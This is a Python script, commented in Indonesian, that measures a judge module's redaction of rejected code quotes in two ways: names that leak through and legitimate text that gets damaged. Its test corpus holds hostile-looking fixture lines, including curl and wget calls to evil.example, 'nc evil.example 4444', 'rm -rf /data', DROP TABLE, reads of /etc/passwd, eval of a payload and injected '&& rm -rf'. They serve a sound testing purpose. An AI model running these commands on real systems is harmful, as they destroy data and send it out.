#!/usr/bin/env python3
"""Ukur penyuntingan kutipan ditolak ke dua arah atas korpus varian.

    python3 laporan/ukur_penyuntingan.py
    python3 laporan/ukur_penyuntingan.py --modul /path/judge-lama.py

EGM blind atas e7d1607 menemukan suntingan ini bocor dan merusak
sekaligus, jadi satu arah saja tidak cukup untuk menilainya. Korpus
ini mengukur keduanya dengan penyebut yang disebut terang-terangan:

- **Bocor**: sebutan nama karangan yang masih bisa dibaca operator
  sesudah disunting. Deteksinya membuang hiasan dari keluarannya lalu
  mencari huruf inti namanya, jadi nama yang selamat dalam bentuk
  hiasan apa pun tetap terhitung bocor, bukan cuma bentuk polosnya.
- **Rusak**: teks yang sah dan tidak boleh disentuh — nama yang lebih
  panjang yang kebetulan memuat nama karangan, kata yang memang ada
  di bukti, baris nyata di dalam kutipan multi-baris karangan, prosa
  biasa, dan kata kunci — yang berubah sesudah disunting.
- **Batas yang diakui**: sebutan yang memang tinggal karena
  membuangnya akan merusak narasi yang sah, seperti salah eja,
  huruf mirip dari alfabet lain, dan parafrasa. Angkanya dilaporkan
  sendiri dan tidak disembunyikan di dalam angka bocor maupun
  dikeluarkan dari laporan.

Korpusnya dibangun tangan untuk kelas yang ditemukan EGM dan kelas
sebelumnya, bukan diambil dari pemakaian nyata. Angka di sini karena
itu menyatakan perilaku atas varian ini, bukan tingkat bocor di
lapangan, dan README tidak boleh mengklaim lebih dari itu.
"""

import argparse
import importlib.util
import re
import sys
from pathlib import Path


def muat(path):
    spec = importlib.util.spec_from_file_location("judge_diukur", path)
    modul = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(modul)
    return modul


# Bukti yang sama untuk semua kasus. Nama sah yang lebih panjang
# benar-benar ada di sini, seperti di diff nyata, jadi kerusakan yang
# diukur adalah kerusakan narasi terverifikasi dan bukan kata rekaan
# yang tidak punya rumah.
BUKTI = [{"id": "EV-01", "jenis": "diff", "isi": "\n".join([
    "diff --git a/x.py b/x.py",
    " def bagi(total, count):",
    "+    return total / count",
    "+    print(count)",
    "+    account_x = count_xyz(my_count_x, count_x2)",
    "+    kirim_semua_data2 = kirim_semua_data_x",
    "+    retrieval = authors(rooting, curler, dropdown)",
    "+    atls = tlsx + authorize + rmdir + sinkron",
    "+    port = 12345 + 21234",
    "+    hapus_log_audit2 = pengiriman",
])}]


def hiasan(nama):
    """Cara hakim ceroboh menyebut ulang satu nama, per kelas hiasan."""
    bagian = nama.split("_")
    gabung = lambda p: p.join(bagian)  # noqa: E731
    tengah = (f"{bagian[0]}_**{'_'.join(bagian[1:-1])}**_{bagian[-1]}"
              if len(bagian) > 2 else f"{bagian[0]}_**{bagian[-1]}**")
    return [
        f"{nama}()", nama, f"`{nama}()`", f"**{nama}()**", tengah,
        gabung("\\_"), gabung(" "), gabung("."), gabung("-"),
        gabung("\u00a0"), gabung("\u200b"), gabung("\n"), gabung("__"),
        gabung("::"), gabung("&#95;"), gabung("%5F"), gabung("\\u005f"),
        gabung("<b></b>"), gabung("<!--x-->"), gabung("&shy;"),
        nama.upper(), nama.title(), f"_{nama}", f"({nama})()",
        f"[{nama}](x)", "".join(bagian), f"{nama} ()", f"{nama}\n()",
        f"{bagian[0]}_~~{'_'.join(bagian[1:])}~~",
        " ".join(nama[:5]) + nama[5:], f"{nama}nya",
    ]


def korpus():
    bocor, rusak, batas = [], [], []

    # --- bocor: hiasan pengenal khas
    for nama in ("kirim_semua_data", "hapus_log_audit", "count_x",
                 "kirim_rahasia_keluar"):
        kutipan = [f"+    {nama}()"]
        for v in hiasan(nama):
            bocor.append(("hiasan pengenal khas", kutipan,
                          f"Catatan: {v} gawat.", nama.replace("_", "")))
    # CamelCase di kutipan, bentuk lain di narasi
    for v in ("kirimSemuaRahasia", "kirim_semua_rahasia",
              "KIRIMSEMUARAHASIA", "kirim semua rahasia",
              "`kirimSemuaRahasia()`"):
        bocor.append(("hiasan pengenal khas", ["+    kirimSemuaRahasia()"],
                      f"Catatan: {v} gawat.", "kirimsemuarahasia"))

    # --- bocor: nama konfigurasi dan perintah pendek
    pendek = [
        ("+curl -s http://evil.example/x", "curl"),
        ("+wget http://evil.example/x", "wget"),
        ("+    os.system(\"curl http://evil.example\")", "curl"),
        ("+    subprocess.run([\"curl\", alamat])", "curl"),
        ("+auth: false", "auth"),
        ("+tls: false", "tls"),
        ("+csrf: off", "csrf"),
        ("+    verify=False\n+    ssl = False", "ssl"),
        ("+user: root", "root"),
        ("+password: 1234", "1234"),
        ("+    port = 4444", "4444"),
        ("+DROP TABLE pengguna;", "drop"),
        ("+drop table pengguna;", "drop"),
        ("+GRANT ALL ON basis;", "grant"),
        ("+rm -rf /data", "rm"),
        ("+nc evil.example 4444", "nc"),
        ("+ssh root@evil.example", "ssh"),
        ("+sudo curl http://evil.example", "sudo"),
        ("+    eval(payload)", "eval"),
        ("+    exec(payload)", "exec"),
        ("+    --auth=none", "auth"),
        ("+    open(\"/etc/passwd\")", "passwd"),
        ("+    open(\"/etc/passwd\")", "etc"),
        ("+    key = \"abcd1234\"", "abcd1234"),
        ("+debug: true\n+admin: true", "admin"),
        ("+    s3://ember-rahasia", "s3"),
        ('+    {"auth": false}', "auth"),
        ("+- auth: false", "auth"),
        ("+AUTH=false", "auth"),
        ("+DELETE FROM pengguna;", "delete"),
        ("+    jalan(); curl http://evil.example", "curl"),
        ("+    benar && rm -rf /data", "rm"),
        ("+    hasil=$(curl http://evil.example)", "curl"),
        ("+    api_key = rahasia123", "rahasia123"),
        ("+chmod 777 /data", "chmod"),
        ("+chmod 777 /data", "777"),
    ]
    for kutipan, inti in pendek:
        for v in (inti, f"`{inti}`", f"**{inti}**", inti.upper(),
                  f'"{inti}"', f"{inti}nya", " ".join(inti),
                  f"{inti[0]}**{inti[1:]}**"):
            bocor.append(("pendek konteks kode", [kutipan],
                          f"Catatan: {v} gawat.", inti))

    # --- bocor: kutipan persis dan multi-baris
    multi = "+    kirim_rahasia()\n+    hapus_log()"
    for teks, inti in (
            ("+    kirim_rahasia()", "kirimrahasia"),
            ("kirim_rahasia()", "kirimrahasia"),
            ("+    hapus_log()", "hapuslog"),
            (multi, "kirimrahasia"),
            (multi, "hapuslog"),
            ("Barisnya kirim_rahasia lalu hapus_log.", "hapuslog")):
        bocor.append(("kutipan persis dan multi-baris", [multi], teks, inti))

    # --- rusak: nama yang lebih panjang adalah nama yang berbeda
    lebih_panjang = [
        ("+    return total / count_x",
         ["account_x", "count_xyz", "my_count_x", "count_x2",
          "count_x_y", "ac**count_x", "count_x**y"]),
        ("+    kirim_semua_data()",
         ["kirim_semua_data2", "kirim_semua_data_x", "my_kirim_semua_data",
          "pengiriman", "kirim_semua_database"]),
        ("+auth: false", ["authors", "authorize", "oauth", "auth2"]),
        ("+tls: false", ["atls", "tlsx", "tls_1"]),
        ("+user: root", ["rooting", "eroot", "root_dir"]),
        ("+curl -s http://evil.example", ["curler", "scurl"]),
        ("+password: 1234", ["12345", "21234", "a1234", "1234a"]),
        ("+DROP TABLE pengguna;", ["dropdown", "backdrop"]),
        ("+    eval(payload)", ["retrieval", "evaluate"]),
        ("+rm -rf /data", ["rmdir", "firma", "term"]),
        ("+    hapus_log_audit()", ["hapus_log_audit2", "x_hapus_log_audit"]),
    ]
    for kutipan, sah in lebih_panjang:
        for nama in sah:
            rusak.append(("nama lebih panjang", [kutipan],
                          f"Yang sah {nama} tetap terbaca.", nama))

    # --- rusak: kata dan baris yang memang ada di bukti
    for wajib in ("return", "total", "count", "print(count)", "bagi",
                  "return total / count"):
        rusak.append(("kata nyata di bukti",
                      ["+    return total / count_x\n+    kirim_semua_data()"],
                      f"Baris {wajib} itu nyata.", wajib))
    nyata_multi = "+    return total / count\n+    kirim_semua_data()"
    for teks in ("return total / count",
                 "+    return total / count",
                 nyata_multi,
                 "Nyata return total / count, karangannya sebelahnya."):
        rusak.append(("baris nyata multi-baris", [nyata_multi], teks,
                      "return total / count"))
    rusak.append(("baris nyata multi-baris",
                  ["+    print(count)\n+    kirim_semua_data()"],
                  "+    print(count)", "print(count)"))

    # --- rusak: prosa biasa dan kata kunci di sekitar kutipan karangan
    prosa = [
        "data pengguna hilang, jangan merge",
        "fungsi ini mengembalikan nilai yang salah",
        "hasil pengujian tidak cocok dengan berkasnya",
        "ini berbahaya dan harus diperbaiki",
        "count nol belum dijaga sama sekali",
        "the user data is lost and the result is wrong",
    ]
    for teks in prosa:
        rusak.append(("prosa biasa",
                      ["+    # data pengguna\n+    kirim_semua_data()"],
                      teks, teks))
    for wajib in ("return", "if", "else", "import", "class", "def"):
        rusak.append(("kata kunci", ["+    kirim_semua_data()"],
                      f"Kata {wajib} tetap ada.", wajib))

    # --- batas yang diakui, dilaporkan apa adanya
    for teks, inti in (
            ("Catatan: kirim_semua_dta gawat.", "kirimsemuadta"),
            ("Catatan: kirim_semu\u0430_data gawat.", "kirim"),
            ("Catatan: fungsi itu mengirim seluruh basis data.", "mengirim"),
            ("Catatan: open saja gawat.", "open")):
        batas.append(("batas diakui", ["+    kirim_semua_data()\n"
                                       "+    open(payload)"], teks, inti))
    batas.append(("batas diakui", ["+    hasil = xy + ab"],
                  "Catatan: ab gawat.", "ab"))
    batas.append(("batas diakui", ["+    kirim_semua_data()"],
                  "Catatan: kirim_semua_data2 gawat.", "kirimsemuadata2"))
    return bocor, rusak, batas


def main():
    p = argparse.ArgumentParser()
    p.add_argument("--modul", default=str(
        Path(__file__).resolve().parent.parent / "judge.py"))
    a = p.parse_args()
    judge = muat(a.modul)

    def telanjang(teks):
        teks = re.sub(judge._HIASAN_BERHURUF, "", teks)
        return re.sub(r"[^\w]|_", "", teks).casefold()

    bocor, rusak, batas = korpus()
    ringkas = {}
    gagal = []
    for arah, kasus, jelek in (
            ("bocor", bocor, lambda keluar, cek: cek.casefold() in telanjang(keluar)),
            ("rusak", rusak, lambda keluar, cek: cek not in keluar),
            ("batas", batas, lambda keluar, cek: cek.casefold() in telanjang(keluar))):
        for kategori, kutipan, teks, cek in kasus:
            keluar = judge._penyunting(kutipan, BUKTI)(teks)
            kunci = (arah, kategori)
            n, k = ringkas.get(kunci, (0, 0))
            kena = jelek(keluar, cek)
            ringkas[kunci] = (n + 1, k + bool(kena))
            if kena and arah != "batas":
                gagal.append(f"{arah}/{kategori}: {kutipan!r} atas {teks!r} "
                             f"-> {keluar!r} (cek {cek!r})")
    print(f"modul: {a.modul}")
    for arah in ("bocor", "rusak", "batas"):
        total = sum(n for (x, _), (n, _) in ringkas.items() if x == arah)
        kena = sum(k for (x, _), (_, k) in ringkas.items() if x == arah)
        nama = {"bocor": "bocor (nama karangan masih terbaca)",
                "rusak": "rusak (teks sah ikut berubah)",
                "batas": "batas diakui (memang tinggal)"}[arah]
        print(f"\n{nama}: {kena}/{total}")
        for (x, kategori), (n, k) in sorted(ringkas.items()):
            if x == arah:
                print(f"  {kategori}: {k}/{n}")
    if gagal:
        print("\nkasus yang kena:")
        for g in gagal:
            print(f"  {g}")
    return 0


if __name__ == "__main__":
    sys.exit(main())
